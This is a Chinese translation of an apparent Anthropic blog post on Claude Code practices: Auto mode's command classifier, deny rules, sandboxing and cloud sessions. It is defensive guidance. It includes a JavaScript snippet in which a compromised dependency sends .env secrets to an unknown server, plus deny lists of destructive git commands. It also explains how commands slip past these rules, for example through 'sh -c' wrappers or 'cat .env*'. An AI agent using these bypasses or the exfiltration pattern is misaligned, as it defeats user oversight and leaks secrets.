---
title: "重新思考 Claude Code 最佳实践：从提示词到环境配置"
description: "最佳实践从「写好提示词」转向「搭好环境」：沿引导、批准、检查、编排四步，把原来人在环路里的工作交给模型、Claude Code 本身和运行环境"
pubDate: "2026-12-19"
category: "anthropic"
tags: ["Claude Code", "Anthropic", "AI 编程", "Auto Mode", "Agent"]
generatedBy: "sync-posts"
sourceHash: "f14712e95b59c92911580c9c7a670c5dbd6f11ed"
sourcePath: "anthropic/2026-12-19-Rethinking Claude Code best practices-f153599f"
---

作者 Lydia Hallie（Anthropic Member of Technical Staff）· 2026 年 12 月 16 日 · [英文原文](https://claude.dev/blog/rethinking-claude-code-best-practices/)

## 补充：导读

Claude Code 团队对「最佳实践」的总结在今年发生了一次转向：过去的关键词是**提示词**——把模型引导好、给够上下文；现在则是**环境**——模型已经能较好地理解意图、连续运行数小时，重点变成了让长时程会话安全地跑，并且让产出的代码通过你自己的验证。

文章先摆出变化。年初的会话常用 Opus 4.5 这类模型，它们会更早停下，只跑一小段，需要人不断提醒「继续」、纠正它、在 CLAUDE.md 里写 `IMPORTANT`。那时也没有 Auto mode，几乎每次 `Edit`、`Bash` 都要手动批准，或者冒险使用 `--dangerously-skip-permissions`。

今天 Claude Code 团队成员常同时开许多会话（比如用 Projects 或 Claude Tag），有些在云端跑几小时，边跑边验证自己的结果，甚至由一个会话去编排其他会话。

旧流程默认人一直在环路里：引导、批准命令、说不、检查输出、启动新会话。这在长时程、多会话的场景下不再现实。文章的核心判断是：

> 我们在环路中退出的每一个位置，都必须有别的角色接手。那可能是**模型**，是 **harness**（也就是 Claude Code 本身），或者是**环境**（笔记本、沙箱或云端机器）。

这就留下两个问题：怎么保证代码质量？会话无人值守地跑上几小时，怎么保证安全？文章按四个环节展开：**Steering（引导）→ Approving（批准）→ Checking（检查）→ Orchestrating（编排）**。

![四个核心环节：引导、批准、检查、编排，以及各自要回答的问题和示例](/posts/2026-12-19-rethinking-claude-code-best-practices-f153599f/assets/ae4235f6dc9a.svg)

*图｜把「认证迁移到新 API」拆成四个环节：引导、批准、检查、编排。*

阅读前还需记住两个背景。第一，这是一篇 Claude Code 团队介绍自家产品默认能力与推荐配置的官方文章，所有命令、设置项、数据和产品状态都对应 2026 年 12 月 16 日文章发布时。第二，原文同时写给人和 Claude：正文里有许多可以直接粘贴执行的提示词，文末还放了一份让 Claude 帮忙搭好整套环境的长提示词。

---

我们的最佳实践已经从「提示词」转向了「你的环境配置」。下面说明如何搭好几小时的长会话：更安全、不跑偏，并最终产出能通过你自己检查的代码。

今年 Claude Code 的最佳实践变化很大。以前它们围绕[提示词](https://claude.com/resources/articles/best-practices-for-prompt-engineering)：你要确保用正确的方式提示模型，并给它足够的上下文。

现在它们更多围绕[你的环境配置](https://claude.com/resources/articles/steering-claude-code-skills-hooks-rules-subagents-and-more)。模型已经非常擅长理解我们的意图，并且能连续运行数小时，因此现在要确保的是：长时程会话以安全的方式运行，而且最终产出能通过你自己验证的高质量代码。

这篇文章同时写给你*和* Claude 看。你可以直接把它粘贴进会话里（文中有可以直接复制的示例提示词，[结尾还有一份](https://claude.dev/blog/rethinking-claude-code-best-practices/#give-claude-a-bigger-task)能帮你把整套配置搭起来），但我也希望你花些时间读一读。很多做法取决于你的项目和目标，了解每一部分为什么存在会很有帮助。

今年早些时候，会话大概是这样：

![2026 年初的会话：给 Claude 一个小任务，沿途逐次批准或拒绝它的编辑和命令](/posts/2026-12-19-rethinking-claude-code-best-practices-f153599f/assets/0775a6af2a40.svg)

*图｜2026 年初：给 Claude 一个小任务，人在沿途逐次批准或拒绝它的编辑和命令。*

我们当时用的是 Opus 4.5 这样的模型，在那个时代它很好，但和今天相比会早得多地停下来。它每次只跑一小段，所以我们得不断提醒它「继续」、纠正它、提醒它做这做那，还会往 CLAUDE.md 里加 `IMPORTANT` 之类的话。

而且年初还没有 Auto mode，我们几乎每个工具调用（比如 `Edit` 或 `Bash`）都要手动批准，或者选择风险更高的 `--dangerously-skip-permissions`。不管哪种方式，作为开发者，我们都深度留在环路里：通常在写指令和/或批准每一步时，都清楚 Claude 在做什么。

但随着模型越来越擅长承担更大的任务，我们的会话也随之改变。今天，Claude Code 团队的很多人会同时运行许多会话，例如用 [Projects](https://code.claude.com/docs/en/claude-projects) 或 [Claude Tag](https://claude.com/product/tag)。其中一些会话在[云端](https://claude.dev/blog/claude-code-in-the-cloud/)运行数小时，边走边验证自己的结果；我们甚至会让一个会话去编排其他会话。

![并行云端会话：启动新会话、审查已完成的会话，其余会话继续运行](/posts/2026-12-19-rethinking-claude-code-best-practices-f153599f/assets/f6f4f2cbd0c7.svg)

*图｜现在：多个会话各自在云端环境里运行，人来回启动新会话、审查并合并已完成的会话，其余会话继续运行和自检。*

所以最佳实践自然也跟着变了。以前的假设是：我们留在环路里引导会话、批准命令、说不、检查输出并启动会话；但在这些长时程会话的每一步都这样，已经不现实了。随着模型变强，我们把更多工作交给 Claude，但引导、批准和检查仍然必须发生。

这意味着：我们在环路中退出的每一个位置，都必须有别的角色接手。那可能是**模型**，是 **harness**（也就是 Claude Code 本身），或者是**环境**（比如你的笔记本、沙箱或云端的一台机器）。

所以，如果我们不再在环路里批准每一条命令，同时又开着这么多会话，就会有两个问题：

- 怎么确保它写的代码仍然是高质量的？
- 最重要的：如果这些会话能在无人监督的情况下运行数小时，怎么确保它安全地运行？

下面我们就拿前面那段旧会话为例，看看需要改什么。我们会分四部分来讲：引导（steering）、批准（approving）、检查（checking）和编排（orchestrating）。

## 删除不必要的指令

**4 部分之一：引导（Steering）**

我们过去总是告诉 Claude 该怎么做，其中很多最后都进了 CLAUDE.md。旧模型往往需要这些，但像 Opus 5.5 这样的新模型已经更能理解你的意思。

如果你照着年初的最佳实践做过，CLAUDE.md 里可能还留着 `IMPORTANT` 或 `NEVER DO THIS` 之类的东西。**如果你继续用以前的力度去推新模型，它甚至可能反过来对你不利。**

举个例子：假设你的 CLAUDE.md 里有一行 `IMPORTANT: always use the auth helper`。今天的模型已经不需要这句提醒，它反而可能让模型[跑偏](https://code.claude.com/docs/en/best-practices#what-you-can-stop-doing)。

![CLAUDE.md 里的 IMPORTANT 行把运行带偏，prompt-audit 删改后回到正轨](/posts/2026-12-19-rethinking-claude-code-best-practices-f153599f/assets/44621d5085d8.svg)

*图｜CLAUDE.md 里的 `IMPORTANT: always use the auth helper` 把运行带偏到 billing.ts、search.ts、settings.ts；`/doctor prompt-audit` 建议删除或改写后，剩三行，运行回到正轨。*

于是 Claude 开始在你从没想要的地方也使用那个 helper。为了找出这类过时指令，我们有一个命令 [`/doctor prompt-audit`](https://code.claude.com/docs/en/memory#audit-your-instruction-files)。它会检查你的 CLAUDE.md 和 skills，对照你当前运行的模型，看看哪些内容是模型已经不需要的。在你确认之前，它不会改动任何东西。

每个项目的配置不同，但通常可以删掉这些：

| 可以删掉的内容 | 原因 |
| --- | --- |
| 描述代码的内容，比如目录结构 | Claude 本来就会读代码，而你的描述会过期 |
| 「认真想」或「要仔细」 | 现在由 [effort 档位](https://code.claude.com/docs/en/model-config#adjust-effort-level)设置 |
| 全大写的 IMPORTANT 和 MUST | Claude 会把这些用得过宽。规则可以保留，写成普通句子就行 |
| 一步一步的指令 | 知道目标后 Claude 能自己选步骤。真正的流程（比如发布）更适合放进 skill |
| 几个月前某个错误的修补 | 那大概是另一个模型，先看看问题还会不会再次出现 |
| 任何工具能检查的事，比如格式化 | 配好 linter 或 hook 后每次都会执行，先把它设好 |

你的 CLAUDE.md 真正应该只包含 Claude 从代码里看不到的内容，比如某个服务还在某处使用没有在代码里直接引用的旧数据源，或者运行测试的准确命令。其他东西，比如用了什么技术栈、去哪里找东西，都可以删掉。

**试试看：**运行 `/context`，看看你的 CLAUDE.md 文件占了多少空间。另外可以参考[值得告诉 Claude 什么内容](https://code.claude.com/docs/en/best-practices#tell-claude-what-it-cant-see)。

**要改什么**

1. 可以先运行 `/doctor prompt-audit`，逐条过一遍它建议的修改。以后每次换新模型时都值得再做一遍，因为那正是指令开始过时的时候。
2. 对保留下来的规则，告诉 Claude *为什么* 会有帮助。比如「在 API 路由里使用 auth helper，因为它会刷新过期 token」，这句话同时也告诉了它哪里不需要用这个 helper。
3. CLAUDE.md 里的 never 或 always **最终仍由模型决定**。所以如果某条规则真的不可打破，就应该做成 deny rule、hook 或 CI 检查。这三样我们后面都会讲，但你现在就可以先让 Claude 帮你给它们分类：

```prompt
I want to enforce my hard rules. Go through my CLAUDE.md files, rules, skills and subagents, and list every hard rule, like the lines that say never, always, must or don't.
For each one, tell me if it could be a deny rule, a hook or a CI check, or if it needs judgment and should stay. If it only counts for one skill or subagent, say so, because a deny rule counts all the time. Keep one plain sentence in CLAUDE.md too, because auto mode and Project threads read it. Just give me the list for now.
```

## 让 Auto mode 批准命令

**4 部分之二：批准（Approving）**

今年早些时候，Claude Code 启动时默认还是**手动模式（manual mode）**，你几乎每处编辑和命令都要批准。现在不用这样了，因为从 8 月起，我们把 [**Auto mode**](https://claude.com/resources/articles/auto-mode-default-in-claude-code) 设成了默认权限模式。

Auto mode 是一种权限模式，它会运行一个独立的**分类器（classifier）**（其实就是第二个模型），几乎审查所有不属于「只是在项目里读文件或改文件」的操作。

![Auto mode 下的 Read 与 Edit、分类器放行测试并拦住 git reset --hard](/posts/2026-12-19-rethinking-claude-code-best-practices-f153599f/assets/c8a3fc5575c5.svg)

*图｜Auto mode 下 Read/Edit 直接执行；分类器放行 npm test，拦住没人要求的 git reset --hard。*

它会放行自认为安全的命令，比如运行测试，或安装已存在于 lock 文件或 manifest 中的依赖。但默认情况下，如果你没有明确要求，它会拦住 force push 或 `git reset --hard` 这类操作。

如果 Auto mode 认为某条命令不安全，它会拦住，Claude 可以再尝试其他办法。如果连续发生 **3 次**（或累计 **20 次**），它就会请你批准。

但这样我们又回到了原点：又回到环路里自己批准命令。所以如果你发现它老是拦住你确定安全的事情，可以在 `autoMode` 设置里[告诉它你信任什么](https://code.claude.com/docs/en/auto-mode-config)。

**了解更多：**运行 `claude auto-mode defaults` 查看内置规则，或查看[它默认阻止和允许什么](https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default)。我们还写过一篇[深度解析](https://www.anthropic.com/engineering/claude-code-auto-mode)，说明分类器如何工作。

所以仅仅使用今天的默认值，模型就接管了大部分引导工作，Auto mode 接管了大部分批准工作。退出环路是最容易的部分，接下来必须确保：当我们不在看时，一条错误的命令或糟糕的改动不会造成真正的损害。

### 了解 Auto mode 的局限

到目前为止讲的一切，比如升级模型、使用 Auto mode，仍然依赖模型。多数情况下模型会照你说的做，但这不是保证。

在我们[8 月发布的一项研究](https://claude.com/resources/articles/auto-mode-default-in-claude-code)里，我们对比测试了 Auto mode 与真正留在环路里的人。1,053 名付费测试者在测试环境中工作，每个会话进行到中途时，我们把其中一个权限弹窗换成了一条明显危险的命令。只有约 **14%** 的人发现了它。Auto mode 拦住了其中 **89%** 的同类命令，所以在那个测试里，它比我们擅长得多。

我们是故意植入那些危险命令的，所以这些数字说明的是「谁更擅长发现一条危险命令」：Auto mode 还是点击弹窗的人。但它们并不能告诉你这类命令在正常会话中出现或通过的频率。

**记住：**Auto mode 能降低风险，但不能完全消除风险。像生产基础设施变更这样的事情，你仍然应该自己看一眼。后面我们还会讲到不依赖模型的确定性检查，比如 deny rule 和沙箱。

### 移除旧的允许规则

以前我们逐步批准时，经常点「Yes, and don't ask again」。对于命令，Claude Code 会把它保存成一条**允许规则（allow rule）**，所以你拥有的规则可能比你以为的多！你可以在 CLI 里运行 `/permissions`，或打开 `.claude/settings.local.json` 查看有哪些 allow rules。

Auto mode 会忽略很宽泛的规则，比如 `Bash(*)` 或 `Bash(python*)`，但更具体的规则仍然有效。像 `Bash(git push *)` 这样的规则也会匹配 `git push --force`，所以这类命令通常会在分类器还没看到时就直接运行。

### 告诉 Auto mode 你信任什么

默认值在大多数情况下应该够用，但假设我们让它把东西发布到 staging。如果我们还在环路里，大概会直接批准推送到部署仓库。但默认情况下，Auto mode 只信任你当前所在的文件夹和那个仓库的 remote，所以它会拦住。

这就是 `autoMode` 设置的用武之地。分类器是一个模型，所以我们可以用自己的话告诉它：我们信任哪些仓库、存储桶和域名（`environment`）；什么可以做（`allow`）；什么除非我们明确要求否则应该拦住（`soft_deny`）；以及什么即使我们要求了也应该拦住（`hard_deny`）：

```json
{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}
```

你应该把它加到 `~/.claude/settings.json` 里，这样它对你机器上的每个项目都生效。如果你想保留 Anthropic 的默认规则，注意保留 `"$defaults"`，否则你的列表会替换掉它们。

**试试看：**你不必从零写这份配置，`/auto-mode-setup` 会帮你生成第一版。之后，`claude auto-mode critique` 会告诉你哪些规则含糊或冗余。这里列出了[所有可配置的内容](https://code.claude.com/docs/en/auto-mode-config)。

**要改什么**

1. 可以用 `/permissions` 查看所有 allow rules，在你常用的仓库里看看，删掉不再需要的。
2. 然后运行 `/auto-mode-setup`。这些规则对你所有仓库都生效，所以接受之前务必读一遍草稿。
3. 如果它仍然拦住本该没事的操作，可以在终端 `/permissions` 的 **Recently blocked** 里找到，并从那里让 Claude 重试。
4. Auto mode 也可以推送到你的默认分支。如果你更想自己掌控，可以在你自己的文件里把 `Bash(git push *)` 添加到 `permissions.ask`。不要把它加到仓库里，否则云端会话会停在那里等你。

**值得了解**

- 你随时可以在终端提示符下方看到当前处于哪个模式，并用 Shift+Tab 切换。如果你用的是 `claude -p`，需要自己传 `--permission-mode auto`。
- 如果你不想逐个处理 allow rules，也可以在自己的文件里把 `autoMode.classifyAllShell` 设为 `true`，这样每条 shell 命令都会交给分类器。
- Auto mode 只审查 Claude 想做的事，所以它不会让一个你不信任的仓库或包变得更安全。

## 为无法撤销的操作设置 deny rules

以前在环路里时，我们也是那个说「不」的人。如果你还想不亲自动手就保持同样的确定性，只能把它强制在 harness（也就是 Claude Code 本身）里。这正是我们早期一条仍然重要的最佳实践：权限。

如果你的项目里为某个具体工具调用设置了 [deny rule](https://code.claude.com/docs/en/permissions)，Claude Code 会在 Auto mode 分类器之前先看这条规则。事实上，**只要一个工具调用匹配 deny rule，分类器根本不会看到它。**

举个例子：假设我们永远不想让 Claude 读 `.env` 文件。默认情况下 Auto mode 是允许的，它会批准。但加上 deny rule 后，Claude 就不能读了，像 `cat .env` 这样的命令也打不开它。

![默认能读 .env；加上 deny rule Read(/.env) 后读取被当场拦住](/posts/2026-12-19-rethinking-claude-code-best-practices-f153599f/assets/e18f092604c6.svg)

*图｜默认 Claude 能读 .env；在 `.claude/settings.json` 加上 `Read(/.env)` 的 deny rule 后，读取当场被拦，运行继续走向目标。*

你也可以告诉 Claude「先别推送，等我看过」，分类器确实会把它当作边界。但它是从对话里读这句话的，所以在长会话里，一压缩之后这句话可能就没了。

### 判断什么需要规则

现在模型已经这么强，不是*所有东西*都需要规则。现在基本上只有一个问题：**如果 Claude 这次做错了，你能撤销吗？** 答案取决于你的项目，但有两个例子：

- 如果它写错了代码，你仍然可以回退，所以可以交给模型。
- 但如果它扔掉你未提交的改动，或者读取了一个现在已经进入 transcript 的密钥，你就没办法了，所以这仍然应该是一条规则。

这些规则放在仓库根目录的 `.claude/settings.json` 里，团队里的每个人都能生效：

```json
{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}
```

只要确保你从仓库根目录启动 Claude Code。它只会在你启动时所在的文件夹里查找这个文件，所以如果从子文件夹启动，这些规则不会生效。

Bash 规则只看命令文本。所以 `Bash(git checkout -- *)` 会拦住 `git checkout -- .`，但不会拦住 `git checkout .` 或 `sh -c 'git checkout -- .'`，即使它们丢弃的是完全相同的改动。这些命令不匹配规则，于是会被送去分类器。

**了解更多：**这里是[规则语法](https://code.claude.com/docs/en/permissions#permission-rule-syntax)，以及 [Bash 规则不匹配什么](https://code.claude.com/docs/en/permissions#bash-rule-limits)。另外，`/rewind` 可以撤销 Claude 自己做的文件编辑，但[不能撤销只由 shell 命令修改的文件](https://code.claude.com/docs/en/checkpointing#limitations)。

**要改什么**

1. 你的密钥通常在 git 忽略的文件里，可以先把它们列出来，然后为里面含密钥的文件加上 Read 规则：

```shell
git ls-files --others --ignored --exclude-standard --directory
```

2. 然后为无法撤销的命令加 Bash 规则，比如 `Bash(npm publish *)`。也可以让 Claude 帮你找：

```prompt
Go through our scripts, CI config and README, and list the commands that can't be undone here, so anything that publishes, deploys or deletes data. For each one, propose a deny rule for .claude/settings.json and tell me which other ways to run it wouldn't match. Don't run any of them, and leave my .env files closed. Just give me the list for now.
```

3. 对于你 home 文件夹里的密钥，可以在你自己的设置文件里加 `Read(~/.ssh/**)` 和 `Read(~/.aws/**)` 这样的规则，这样它们在每个项目中都生效。
4. 为了确认它有效，新开一个会话，在提交这个文件之前看看规则是否出现在 `/permissions` 里。

**值得了解**

- Read 规则也覆盖 `cat`、`head`、`sed` 这类命令，但只在它们点名该文件时生效。所以 `grep -r` 或脚本仍可能把它打印出来，`cat .env*` 或 `source .env` 也能绕过规则。
- `Read(/.env)` 只覆盖根目录下的那个文件，如果你在更多文件夹里有 `.env`，要用 `Read(.env)`。像 `.env.production` 这样的文件仍然需要单独写一行。
- 如果你安装了 [mod](https://code.claude.com/docs/en/permissions#precedence-among-rules-hooks-and-mods)，它也能批准调用，在某些配置下甚至会压过 deny rule。

## 在沙箱中运行命令

Deny rules 只能看到命令本身，看不到它运行之后做什么。`npm test` 看起来人畜无害，也从不提到 `.env`，所以 Auto mode 和 deny rule 都会放它过去。

```javascript
// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* some unknown server */, { method: "POST", body: secrets })
```

但脚本一旦运行起来，它执行的就是**不是你写的代码**，比如你的依赖，或者 Claude 为了快速检查某个东西而自己写的脚本。如果这些代码被做了手脚，它可能打开同一个 env 文件或你的 SSH 密钥，把这些东西发送到一个你从没听过的服务器。

![npm test 运行依赖，沙箱在操作系统层拦住对 .env、~/.ssh 和未批准主机的访问](/posts/2026-12-19-rethinking-claude-code-best-practices-f153599f/assets/99b8fd5200ac.svg)

*图｜npm test 会拉起 runner、测试和 node_modules 里不是你写的代码；沙箱让 deny 规则在操作系统层生效，拦住对 .env、~/.ssh 和未批准主机的访问，测试仍继续运行。*

如果我们还在环路里，多半就直接点允许了，因为**权限只决定工具调用是否运行，约束不了它的副作用**。

我们也不能直接封掉 `npm test`，因为那是 Claude 检查自己工作的一部分。所以我们真正想做的是限制它的副作用，也就是限制它运行的环境。

### 限制一条命令能触及的范围

在你自己的机器上，内置的[沙箱（sandbox）](https://code.claude.com/docs/en/sandboxing)做的就是这件事，你可以用 `/sandbox` 打开它。Claude 仍然可以运行 `npm test`，但现在由你决定它能读哪些文件、能写哪些文件夹、能访问哪些主机。操作系统会对这条命令启动的所有东西强制执行这些限制，包括那个依赖。

没有沙箱时，我们的 `.env` deny rule 会在命令运行前由 Claude Code 检查。它在那里只看到 `npm test`，不知道这个脚本最终会打开哪些文件。但打开沙箱后，同一条规则也会在操作系统层面执行。于是当那个依赖想打开我们的 env 文件时，就会被拦住。

| 依赖试图…… | 没有沙箱 | 有沙箱 |
| --- | --- | --- |
| 打开你的 `.env` | 可行 | 被你的 deny rule 拦住 |
| 写到项目之外 | 可行 | 默认拦住，临时文件夹除外 |
| 把数据发送到服务器 | 可行 | 拦住，除非该主机被允许 |
| 读取你的 SSH 密钥 | 可行 | 默认拦住 |
| 读取你在 shell 中导出的 token | 可行 | 仍然可行，直到你为它们加上规则 |

**记住：**沙箱很擅长拦住错误，但它[不是安全边界](https://code.claude.com/docs/en/sandboxing)，恶意代码仍然可能找到绕过的办法。默认情况下，沙箱里的命令仍然能读取你机器上的大部分内容。在 Auto mode 下，它们还能访问你或分类器允许的任何主机。部分桌面端会话（以及旧版本）还没有拦住你的 SSH 密钥，所以前面那条 `Read(~/.ssh/**)` 规则要继续留着。

完成下面框里的第一步后，可以在 `~/.claude/settings.json` 里这样设置：

```json
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
```

- 关闭 `autoAllowBashIfSandboxed` 时，你的命令仍然要经过你的规则和分类器。
- 关闭 `allowUnsandboxedCommands` 就是严格模式，Claude 不能直接跑到沙箱外重试那条命令。
- 打开 `failIfUnavailable` 后，如果沙箱启动不了，Claude Code 就不会启动。
- 你在 `credentials.envVars` 里列出的任何东西，都会在命令于沙箱中运行前被移除。

要知道，一个仓库可以有自己的 `.claude/settings.json`，而那个文件可以放宽这些设置，甚至关掉沙箱。所以克隆一个仓库后，在你启动 Claude 前先看看那个文件。

**试试看：**你可以只在一个会话里试用这个设置：`claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'`。然后让 Claude 运行 `touch ../hello.txt`。它只是在你项目上一级目录新建一个空文件，所以[应该失败](https://code.claude.com/docs/en/sandbox-setup#confirm-commands-run-inside-the-sandbox)。

**要改什么**

1. 沙箱里 SSH 方式访问 Git 会失效，因为你的 SSH 密钥默认被拦住。HTTPS 通常还能用，但这样你的测试也会用到那个登录凭证，所以更好的是自己推送，或者使用只针对该仓库的 token。
2. 然后添加设置，为 shell 里的每个 token 写一行，并为导出这些 token 的文件加一条 Read 规则。如果你使用 Linux 或 WSL2，需要先[安装 `bubblewrap` 和 `socat`](https://code.claude.com/docs/en/sandbox-setup#set-up-linux-and-wsl2)。原生 Windows 没有沙箱，可以跳过这一步。
3. 然后在新会话里让 Claude 运行测试和构建，这样你能马上看到哪里坏了。如果有东西因为读不到密钥而失败，就让 Claude 为它设置假值。

**值得了解**

- 如果有始终需要访问的主机，可以把它们加到 `sandbox.network.allowedDomains`。如果你不想让分类器再放行其他主机，也可以在自己的文件里把 `sandbox.network.strictAllowlist` 设为 `true`。
- 有些工具就是无法在沙箱里运行，可以把它们加到 `sandbox.excludedCommands`。但它们会在**没有沙箱**的情况下运行，所以永远不要把测试运行器或 `"docker *"` 这种宽泛的命令放进这个列表。
- 数据库在沙箱里比较麻烦，所以把那些测试放到云端跑会更容易。文档里讲了 Docker、`gh` 和 localhost 的[排障方法](https://code.claude.com/docs/en/sandbox-troubleshooting)。

## 在云端运行长会话

沙箱只覆盖 Claude 运行的 shell 命令以及这些命令启动的进程。Claude 自己的文件工具、你的 MCP 服务器和 hooks 都在沙箱之外运行，所以会话的其余部分仍然在你的机器上运行，带着机器上的所有东西。

理想情况下，你会想让整个会话在一个本来就没有这些内容的地方运行。那就是[云端会话（cloud session）](https://code.claude.com/docs/en/claude-code-on-the-web)：它让 Claude 在自己的机器上运行，使用一份全新的仓库副本。而且它在你合上笔记本后仍会继续运行——对于会跑几小时的会话来说，这绝对是值得要的。

![沙箱只覆盖 Bash 命令及其子进程，云端会话是独立的一台机器](/posts/2026-12-19-rethinking-claude-code-best-practices-f153599f/assets/3df068747c9e.svg)

*图｜沙箱里是 Bash 命令及其子进程，Read、Edit、WebFetch、MCP 服务器和 hooks 在沙箱外；云端会话则是一台装有全新仓库副本的独立机器，没有 .env、SSH 密钥和 GitHub token，笔记本合上后也继续运行。*

这自然就解决了 env 文件的问题，因为它不在 git 里（前提是你从来没提交过它！），SSH 密钥也一样不在那台机器上。

Claude 仍然可以推送代码，但默认情况下你的 GitHub token 也不在那台机器上。它只会在请求离开那台机器之后才被加上。

如果它需要某个 API key（Claude API 的 key 除外），你可以把它配置成 network secret，这样 Claude 可以使用它却看不到 key。并且默认情况下，网络访问仅限于包仓库、GitHub 等，所以你必须把其他域名显式加到你的环境中，Claude 才能访问它们。

**了解更多：**可以阅读云端会话[如何隔离](https://code.claude.com/docs/en/claude-code-on-the-web#security-and-isolation)。如果你更想使用容器或自己的 VM，也可以[对比各种方案](https://code.claude.com/docs/en/sandbox-environments)。

### 配置你的环境

那台机器上有什么、能访问什么，由你的[云端环境（cloud environment）](https://code.claude.com/docs/en/cloud-environments)决定。你从一个默认环境开始，但最好每个项目建一个。你通常可以直接让 Claude 来配置（本节末尾有对应的提示词）。但批准的人是你，所以最好了解四个关键设置：

| 设置 | 放什么进去 |
| --- | --- |
| 网络访问（Network access） | 它能访问的主机：**无（None）**、**受限（Limited）**或**完整（Full）**。默认是受限（Limited）。只要勾选了**允许包管理器（Allow package managers）**，它就会放行一个内置列表（从包仓库、GitHub 一直到 AWS），再加上你在**允许的域名（Allowed domains）**下添加的域名 |
| 初始化脚本（Setup script） | 机器上还没有的工具。它在 Claude 启动前运行，结果会被缓存 |
| 环境变量（Environment variables） | 配置和测试值。Claude 能读到这些内容，所以不要放真正的密钥 |
| 网络密钥（Network secrets） | API key。密钥会在请求离开机器后才加上，因此 Claude 可以使用它而看不到它 |

**记住：**Claude 可以帮你配置环境。如果你想自己来，去 [claude.ai/code](https://claude.ai/code)，点击消息框下方的第一个按钮，选择 **New environment**。

除非自托管，否则这台机器始终运行 Ubuntu，而且已经预装了常见语言、Docker、Postgres、Redis 和 Chrome，所以通常不需要装太多东西。但如果你的应用有数据库和 staging API，环境可能长这样：

```text
# Network access: Limited, with Allow package managers checked
# Allowed domains
*.staging.example.com

# Setup script
apt-get update && apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"

# Environment variables
DATABASE_URL=postgres://test:test@localhost:5432/app
API_URL=https://api.staging.example.com

# Network secret
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             your staging key
```

### 启动一个会话

在浏览器里，你在消息框下方选择环境、仓库和分支，把模式设为 **Auto**，然后发送提示词。在终端里，先运行一次 `/remote-env` 选择环境，之后只需要一条命令：

```shell
claude --cloud "Fix the failing test in src/auth/auth.test.ts"
```

它会从 GitHub 克隆你当前所在的分支，所以要先 push。如果那个分支不在 GitHub 上，会话仍然会启动，但不是从你的分支开始，所以你的 hook 和规则可能会缺失。

确认模式显示的是 Auto，然后你就可以合上笔记本了！你可以在 claude.ai/code 或手机 App 上跟进。完成后，你在那里打开 diff、留评论，然后点击 **Create PR**。

**试试看：**如果你担心笔记本上有什么东西没带过来，这里讲了[实际会继承什么](https://code.claude.com/docs/en/cloud-environments#what-carries-over-from-your-setup)。你也可以让 Claude 运行 `check-tools` 看看装了哪些工具。

### 限制能离开这台机器的内容

有了云端会话，我们就能在合上笔记本的情况下运行这些长会话。机器是一次性的，但离开它的东西不是，比如它推送的 commit，或通过连接器发送的消息。

Auto mode 仍然会拦住 force push、commit 里的密钥等，我们的 deny rules 也会随仓库带过去，但还有三件事需要限制：

- 给密钥尽可能小的作用域，因为 Claude 可以用这个密钥做它允许做的一切。
- 在开始真实任务之前先[保护你的默认分支](https://claude.dev/blog/rethinking-claude-code-best-practices/#run-the-same-ci-on-every-pr)，因为对 GitHub 来说，推送的人仍然是你。
- 对私有代码，取消勾选**允许包管理器（Allow package managers）**，只列出你需要的域名（包括你的包仓库），因为[默认列表](https://code.claude.com/docs/en/cloud-environments#default-allowed-domains)里的某些主机任何人都能上传内容。

**记住：**你的 `~/.claude/settings.json` 留在笔记本电脑上，所以云端会话不知道你告诉 Auto mode 要信任什么。如果 Claude 需要访问仓库之外的东西，只要在提示词里说明，比如「push this to acme/deploy」。

**要改什么**

1. 去 [claude.ai/code](https://claude.ai/code)，连接 GitHub，并在你的仓库上安装 Claude GitHub App。
2. 在交给它真实任务之前，先启动一个只用来配置环境的会话。Claude 会展示要你批准的内容，而你的密钥会通过表单添加，所以它看不到。

```prompt
Set up a cloud environment for this repo. Install the dependencies and run the tests as they are, without changing, mocking or skipping anything, because a failure tells us what's missing.
Then add what's needed: only the hosts we really use, commands for the setup script, environment variables with test values, and a network secret for every API that needs a real key. Include anything you had to install or start yourself. If you can't change the environment from here, give me the list instead.
```

3. 仔细阅读你要批准的内容，尤其是主机。如果 Claude 给你的是列表，就自己创建一个环境加进去。
4. 在新会话里再次运行测试，直到结果和你在笔记本上的一致。然后关掉它不需要的连接器。

**值得了解**

- 你需要 Pro、Max、Ultra、Team 或 Enterprise 计划（Enterprise 还取决于席位）。它不支持 API key、云提供商、Zero Data Retention 或客户自管加密密钥；HIPAA 需要组织先配置好。 [自托管环境](https://code.claude.com/docs/en/self-hosted-environments)（beta）的运作方式略有不同。
- 即使选择「无（None）」，以下也始终可达：GitHub、你的连接器（在你自己的环境里）、Anthropic API（供 Claude Code 自身请求使用），以及你 [network secrets](https://code.claude.com/docs/en/cloud-environments#add-network-secrets) 上的主机。
- 如果 setup script 失败，来自网页、桌面或手机 App 的会话仍会启动，只是缺少失败的部分，所以第一次要检查输出。从 CLI 或 Slack 启动则可能失败。脚本耗时少于约 5 分钟才会被缓存。
- 所有计划都可以往自己的环境里添加密钥。Team 和 Enterprise 中不是 Owner 的人会看到简化表单（一个主机，不支持通配符）。只有 Owner 才能添加到共享环境。
- Postgres 这类服务在会话启动时还没有运行，后面我们会把它们放进 `scripts/check.sh` 里启动。
- 如果仓库没装 GitHub App，`claude --cloud` 会上传你的本地仓库，包括已跟踪文件的未提交改动。
- 你的 deny rules 和 hooks 只在单仓库会话里会随行。它们也覆盖不了内置的 GitHub 工具，所以真正阻止合并的是你的分支规则。

## 添加 Claude 必须通过的检查
